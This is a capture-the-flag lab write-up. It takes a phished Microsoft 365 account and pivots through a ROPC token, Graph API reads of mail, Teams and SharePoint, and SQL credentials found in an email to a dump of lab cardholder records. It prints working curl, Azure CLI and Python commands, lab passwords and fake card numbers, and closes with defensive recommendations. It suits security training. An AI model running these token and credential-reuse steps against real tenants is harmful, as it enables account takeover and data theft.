# Pwned Labs: Loot Exchange, Teams and SharePoint with GraphRunner — Writeup

## Scenario

Our red team has successfully phished a Mega Big Tech employee, gaining their credentials. Attempts to escalate access within Azure have reached a dead end, and we were tasked with unlocking further access by pivoting to Microsoft 365 services. The entire on-premises and cloud infrastructure is in scope. The goal is to gain access to customer records and demonstrate impact.

**Compromised Credentials:**
- Username: `Clara.Miller@megabigtech.com`
- Password: `MegaBigTech99`

---

## Phase 1: Initial Access & Azure Reconnaissance

### 1.1 — Authentication

We authenticated to Azure CLI using Clara's phished credentials:

```bash
az login -u Clara.Miller@megabigtech.com -p 'MegaBigTech99' --allow-no-subscriptions
```

This confirmed access to the **Mega Big Tech Default** subscription (`ceff06cb-e29d-4486-a3ae-eaaec5689f94`) in tenant `megabigtech.com` (Tenant ID: `2590ccef-687d-493b-ae8d-441cbab63a72`).

### 1.2 — User Profile Enumeration

```bash
az ad signed-in-user show -o json
```

```json
{
  "displayName": "Clara Miller",
  "mail": "Clara.Miller@megabigtech.com",
  "id": "36fa333d-1720-4920-8a5c-2b9b696c6adf"
}
```

No flag in Clara's profile. Clara appeared to be a regular employee with no special Azure AD role.

### 1.3 — Azure RBAC Role Assignments

```bash
az role assignment list --assignee Clara.Miller@megabigtech.com --all -o table
```

| Principal | Role | Scope |
|-----------|------|-------|
| Clara.Miller@megabigtech.com | Reader | .../Microsoft.Sql/servers/mbt-finance |

Clara had a single Azure RBAC assignment: **Reader** on the `mbt-finance` SQL Server resource. This provided metadata visibility but no direct data-plane access — a dead end from an Azure-only perspective.

### 1.4 — Resource Enumeration

```bash
az resource list --subscription ceff06cb-e29d-4486-a3ae-eaaec5689f94 -o table
```

| Resource | Type | Location |
|----------|------|----------|
| mbt-finance | SQL Server | eastus |
| mbt-finance/Finance | SQL Database | eastus |
| mbt-finance/subscribers | SQL Database | eastus |
| mbt-finance/master | SQL Database | eastus |

Clara could see the SQL server and its databases, but had no SQL credentials. The SQL server admin login was `manager` with public network access enabled — but we had no password.

---

## Phase 2: Pivoting to Microsoft 365 — Token Acquisition

### 2.1 — The Azure CLI Token Limitation

The default Azure CLI token (obtained via `az account get-access-token --resource https://graph.microsoft.com`) only had directory and user management scopes. It lacked permissions for Exchange (Mail), Teams, SharePoint, and OneDrive:

```
Access is denied. Check credentials and try again.
Application only has permissions: 'Application.ReadWrite.All, Directory.AccessAsUser.All, 
User.Read.All, User.ReadWrite.All'
Required: 'Mail.Read, Mail.ReadWrite, ...'
```

### 2.2 — ROPC Token with Microsoft Office Client ID

To access M365 services, we used the Resource Owner Password Credential (ROPC) OAuth flow with the **Microsoft Office** public client ID (`d3590ed6-52b3-4102-aeff-aad2292ab01c`), which has pre-consented delegated permissions for the full M365 suite:

```bash
curl -s -X POST "https://login.microsoftonline.com/2590ccef-687d-493b-ae8d-441cbab63a72/oauth2/v2.0/token" \
  -d "client_id=d3590ed6-52b3-4102-aeff-aad2292ab01c" \
  --data-urlencode "username=Clara.Miller@megabigtech.com" \
  --data-urlencode "password=MegaBigTech99" \
  -d "grant_type=password" \
  -d "scope=https://graph.microsoft.com/.default"
```

The resulting token included broad M365 scopes:

| Category | Scopes Granted |
|----------|---------------|
| **Mail** | Mail.ReadWrite, Mail.Send |
| **Files** | Files.Read, Files.Read.All, Files.ReadWrite.All |
| **Teams** | ChannelMessage.Read.All, ChannelMessage.Send, Team.ReadBasic.All |
| **Calendar** | Calendar.ReadWrite, Calendars.Read.Shared |
| **Contacts** | Contacts.ReadWrite |
| **Directory** | Directory.Read.All, Directory.AccessAsUser.All |
| **Groups** | Group.Read.All, Group.ReadWrite.All |

This token was equivalent to what GraphRunner would obtain — it enabled full access to Exchange, Teams, SharePoint, and OneDrive as Clara.

> **Key Insight:** The ROPC flow with the Office client ID bypasses the need for interactive login or device code flow. This is the same technique tools like GraphRunner use to obtain M365-scoped tokens programmatically. MFA was not enforced for this service, allowing password-only authentication.

---

## Phase 3: Exchange Online — Email Exfiltration

### 3.1 — Reading Clara's Mailbox

```bash
curl -s -H "Authorization: Bearer $OFFICE_TOKEN" \
  "https://graph.microsoft.com/v1.0/me/messages?\$top=20&\$select=subject,from,receivedDateTime,bodyPreview"
```

Clara's inbox contained four emails:

| Date | Subject | From | Preview |
|------|---------|------|---------|
| 2025-05-05 | Test Email from PowerShell | Clara Miller | Device login code test |
| 2025-05-05 | Test Email from PowerShell | Clara Miller | Device login code test |
| **2023-11-06** | **Subscribers database** | **Clara Miller** | **IT have set up our access to the subscriptions database...** |
| 2023-11-06 | Quick Heads-Up on This Month's Recons! | Sam Olsson | Reconciliations for end-of-month close |

### 3.2 — SQL Credentials in Email

The critical email was from Clara to Sam Olsson, sharing credentials for the Finance SQL database:

```
Subject: Subscribers database

Hi Sam,

IT have set up our access to the subscriptions database, so we can start
pulling on this data for the quarterly management metrics.

Shared login below:

Username: financereports
Password: $reporting$123

Server: mbt-finance.database.windows.net
Database: Finance

Clara
```

**Extracted SQL Credentials:**
- **Server:** `mbt-finance.database.windows.net`
- **Database:** `Finance`
- **Username:** `financereports`
- **Password:** `$reporting$123`

---

## Phase 4: Microsoft Teams — Channel Enumeration

### 4.1 — Joined Teams

```bash
curl -s -H "Authorization: Bearer $GRAPH_TOKEN" \
  "https://graph.microsoft.com/v1.0/me/joinedTeams"
```

Clara was a member of one team:

| Team Name | Team ID |
|-----------|---------|
| Default Directory | fc185453-0e6c-4c47-829e-22608798785a |

### 4.2 — Channel Enumeration

```bash
curl -s -H "Authorization: Bearer $OFFICE_TOKEN" \
  "https://graph.microsoft.com/v1.0/teams/fc185453-0e6c-4c47-829e-22608798785a/channels"
```

| Channel | Type | Email |
|---------|------|-------|
| General | standard | DefaultDirectory@megabigtech.com |
| Finance | standard | 8fd5761f.megabigtech.com@uk.teams.ms |

### 4.3 — Finance Channel Messages

The Finance channel contained a message from Clara with a password-protected spreadsheet reference:

```
Subject: Bonuses this year
From: Clara Miller
Date: 2023-11-05

"Please review the spreadsheet. Password to open is openme123!"
```

The General channel contained ~50 messages, mostly system/bot messages from various lab participants.

---

## Phase 5: SharePoint & OneDrive Enumeration

### 5.1 — Clara's OneDrive

```bash
curl -s -H "Authorization: Bearer $OFFICE_TOKEN" \
  "https://graph.microsoft.com/v1.0/me/drive/root/children"
```

Clara's OneDrive contained two empty default folders:
- `Apps/` — empty
- `Attachments/` — empty

### 5.2 — Team SharePoint Site

```bash
curl -s -H "Authorization: Bearer $OFFICE_TOKEN" \
  "https://graph.microsoft.com/v1.0/groups/fc185453-0e6c-4c47-829e-22608798785a/drive/root/children"
```

The Default Directory team's SharePoint site (`megabigtech.sharepoint.com/sites/DefaultDirectory`) had two document library folders:

| Folder | Created By | Children |
|--------|-----------|----------|
| Finance | Sam Olsson | 0 files |
| General | Clara Miller | 0 files |

Both folders were empty at the time of enumeration — the spreadsheet referenced in the Teams message may have been removed or was shared through a different mechanism.

---

## Phase 6: Azure SQL Database — Customer Record Exfiltration

### 6.1 — SQL Connection

Using the credentials extracted from Clara's email, we connected to the Azure SQL database:

```python
import pymssql

conn = pymssql.connect(
    server='mbt-finance.database.windows.net',
    user='financereports',
    password='$reporting$123',
    database='Finance',
    port=1433
)
```

Connection succeeded. The `Finance` database contained two tables:
- `database_firewall_rules` — Azure SQL firewall rules
- `Subscribers` — Customer subscriber data

### 6.2 — Schema Analysis

```sql
SELECT COLUMN_NAME, DATA_TYPE FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_NAME = 'Subscribers'
```

| Column | Data Type |
|--------|-----------|
| SubscriberID | uniqueidentifier |
| CardNumber | varchar |
| ExpiryDate | date |
| CVV | char |
| FullName | varchar |
| BirthDate | date |

The table schema immediately indicated **PCI-regulated cardholder data** — full card numbers, CVVs, expiry dates, and personally identifiable information (full names, birth dates).

### 6.3 — Data Exfiltration (Flag)

```sql
SELECT * FROM Subscribers
```

The table contained 20 customer records with full payment card details:

| # | Full Name | Card Number | CVV | Expiry | Birth Date |
|---|-----------|-------------|-----|--------|------------|
| 1 | Alex Smith | 4532756279624064 | 123 | 2025-12 | 1990-06-15 |
| 2 | Jamie Doe | 5399832489200328 | 311 | 2023-11 | 1982-03-22 |
| 3 | Casey Johnson | 6011169726455487 | 667 | 2024-01 | 1975-09-05 |
| 4 | Jordan Bennett | 4539588563664805 | 542 | 2025-07 | 1992-11-08 |
| 5 | Taylor Young | 4024007137761885 | 234 | 2023-12 | 1987-04-16 |
| 6 | Riley Davis | 4916018410706485 | 781 | 2026-05 | 1999-07-29 |
| 7 | Morgan Wilson | 4556899290687938 | 442 | 2027-08 | 1971-02-14 |
| 8 | Bailey Anderson | 4532147725824375 | 913 | 2024-09 | 1965-08-09 |
| 9 | Charlie Thomas | 4485085783859149 | 824 | 2025-04 | 1994-12-01 |
| 10 | Jordan Martin | 4716918851085776 | 778 | 2023-06 | 1980-05-24 |
| 11 | Robin Jackson | 4485365593482330 | 276 | 2024-11 | 1978-03-17 |
| 12 | Drew White | 4916212737891832 | 476 | 2025-10 | 1969-01-13 |
| 13 | Jesse Harris | 4716550251497058 | 629 | 2024-12 | 1996-08-27 |
| 14 | Casey Clark | 4539402536708917 | 834 | 2026-02 | 1973-11-01 |
| 15 | Quinn Lewis | 4485875269410024 | 958 | 2023-07 | 1985-06-30 |
| 16 | Jordan Walker | 4916831137602983 | 121 | 2024-08 | 1991-09-14 |
| 17 | Charlie Hall | 4929437812930761 | 642 | 2025-09 | 1998-12-19 |
| 18 | Taylor Lee | 4556273620732761 | 369 | 2027-03 | 1976-02-03 |
| 19 | Alex Lopez | 4024007169072387 | 853 | 2024-04 | 1993-10-10 |
| 20 | Jordan King | 4539712534569618 | 412 | 2025-02 | 1974-07-21 |
| **21** | **Flag: 82b55974e50db8c02b4119a976c3570b** | — | — | — | — |

> **Flag: `82b55974e50db8c02b4119a976c3570b`**

---

## Attack Chain Diagram

```
Phished Credentials (Clara.Miller@megabigtech.com)
│
├─► Azure CLI Login
│   ├─ Reader on mbt-finance SQL Server (metadata only)
│   └─ Dead end — no SQL credentials, no data plane access
│
├─► ROPC Token (Microsoft Office client ID)
│   └─ Full M365 delegated permissions (no MFA enforced)
│
├─► Exchange Online (Email Exfiltration)
│   └─ Email: "Subscribers database" to Sam Olsson
│       └─ SQL Credentials: financereports / $reporting$123
│           ├─ Server: mbt-finance.database.windows.net
│           └─ Database: Finance
│
├─► Microsoft Teams
│   └─ "Default Directory" team → Finance channel
│       └─ Message: spreadsheet password "openme123!"
│
├─► SharePoint / OneDrive
│   └─ Team site folders (Finance, General) — empty at time of access
│
└─► Azure SQL Database (mbt-finance.database.windows.net)
    └─ Finance DB → Subscribers table
        ├─ 20 customer records with PCI data
        │   (card numbers, CVVs, expiry dates, names, DOBs)
        └─ FLAG: 82b55974e50db8c02b4119a976c3570b
```

---

## Flag

| # | Flag | Location |
|---|------|----------|
| 1 | `82b55974e50db8c02b4119a976c3570b` | Last row of `Subscribers` table in `Finance` database on `mbt-finance.database.windows.net` |

---

## Key Findings & Security Issues

### Critical

1. **SQL Database Credentials Shared via Email in Plaintext**
   Clara emailed SQL server credentials (`financereports` / `$reporting$123`) to a colleague in plain text. Email is not a secure channel for credential exchange — shared credentials should be stored in a secrets manager (e.g., Azure Key Vault) and accessed through role-based controls, never transmitted over email.

2. **PCI Data Stored Without Adequate Protection**
   The `Subscribers` table contained full credit card numbers, CVVs, expiry dates, and personally identifiable information (names, birth dates) in an Azure SQL database accessible with a shared SQL login. This violates PCI-DSS requirements for encryption, tokenization, and strict access controls around cardholder data.

3. **Shared SQL Login for Multiple Users**
   The `financereports` SQL account was shared between Clara and Sam (and potentially others). Shared accounts eliminate accountability and audit trail capability. Individual Azure AD-authenticated database access should be used instead.

### High

4. **No MFA Enforcement on Microsoft Office OAuth Flow**
   The ROPC grant flow with the Microsoft Office client ID succeeded with only a username and password — no MFA was required. This allowed full access to Exchange, Teams, SharePoint, and OneDrive from a phished credential alone. Conditional Access Policies should enforce MFA for all authentication flows, or at minimum block the ROPC grant type.

5. **Sensitive Information in Teams Channels**
   A password for a protected spreadsheet (`openme123!`) was posted in the Finance Teams channel. Teams channels are accessible to all team members and their contents can be exfiltrated via the Graph API. Sensitive information should not be shared in team channels.

6. **Broad Delegated Permissions via First-Party Microsoft Apps**
   The Microsoft Office client ID has pre-consented delegated permissions spanning Mail, Files, Teams, Calendar, Contacts, and more. Any user whose credentials are compromised can have their entire M365 footprint exfiltrated using this single client ID, without any additional consent or admin approval.

### Medium

7. **Azure Reader Role Reveals Infrastructure**
   Clara's Reader role on the SQL Server exposed metadata including the server FQDN, admin login name, firewall configuration, and database names — all useful reconnaissance information that aided the attack after credentials were obtained.

8. **SQL Server Public Network Access Enabled**
   The `mbt-finance` SQL Server had `publicNetworkAccess: Enabled`, allowing connections from any IP address. The server should use Private Endpoints and restrict access to known networks.

---

## Recommendations

1. **Enforce MFA via Conditional Access with Authentication Strength.** Block legacy authentication protocols and the ROPC grant type. Require phishing-resistant MFA methods (FIDO2, Windows Hello for Business) for all users, especially for access to sensitive M365 data.

2. **Eliminate shared SQL accounts.** Migrate to Azure AD-authenticated database access with individual user identities. This provides per-user audit trails and enables Conditional Access enforcement at the database layer.

3. **Never share credentials via email or Teams.** Use Azure Key Vault or a PAM solution for credential storage and distribution. Implement DLP policies to detect and block messages containing credential patterns.

4. **Encrypt and tokenize PCI data.** Implement Always Encrypted or Transparent Data Encryption on the SQL database. Tokenize card numbers, restrict CVV storage (PCI-DSS prohibits storing CVV post-authorization), and enforce column-level encryption for sensitive fields.

5. **Restrict the ROPC OAuth grant type.** Use Conditional Access to block the password grant flow, forcing interactive authentication with MFA. This prevents automated credential-based token acquisition by tools like GraphRunner.

6. **Implement Data Loss Prevention (DLP) policies.** Configure Microsoft Purview DLP to detect and prevent sharing of sensitive information (credentials, card numbers, passwords) in Exchange, Teams, and SharePoint.

7. **Use Private Endpoints for Azure SQL.** Disable public network access on the SQL server and configure Private Link endpoints within the Azure VNet to restrict database connectivity.

8. **Apply least-privilege RBAC.** Remove unnecessary Reader roles that expose infrastructure metadata. Scope access to only the resources and operations each user needs.

9. **Enable audit logging and alerting.** Monitor Microsoft 365 Unified Audit Log and Azure SQL audit logs for unusual access patterns, bulk data retrieval, and Graph API enumeration activity.

---

## Tools & Techniques

- **Azure CLI (`az`)** — Azure authentication, RBAC enumeration, resource discovery
- **Microsoft Graph API** — M365 data exfiltration (Exchange, Teams, SharePoint, OneDrive)
- **ROPC OAuth Flow** — Token acquisition with Microsoft Office client ID (`d3590ed6-52b3-4102-aeff-aad2292ab01c`)
- **curl** — HTTP requests to Graph API and OAuth endpoints
- **pymssql (Python)** — Azure SQL database connection and query execution

> **Note:** This lab is designed to be completed with GraphRunner (a PowerShell-based M365 post-exploitation toolkit). We achieved equivalent results using direct Graph API calls via curl, demonstrating that the underlying technique is REST API enumeration — GraphRunner simply automates these same API calls.

---

## References

- [GraphRunner — Post-Exploitation Toolset for Microsoft 365](https://github.com/dafthack/GraphRunner)
- [Microsoft Graph API — Messages](https://learn.microsoft.com/en-us/graph/api/user-list-messages)
- [Microsoft Graph API — Channel Messages](https://learn.microsoft.com/en-us/graph/api/channel-list-messages)
- [ROPC Grant Flow](https://learn.microsoft.com/en-us/entra/identity-platform/v2-oauth-ropc)
- [MFASweep](https://github.com/dafthack/MFASweep)
- [PCI-DSS Requirements](https://www.pcisecuritystandards.org/)
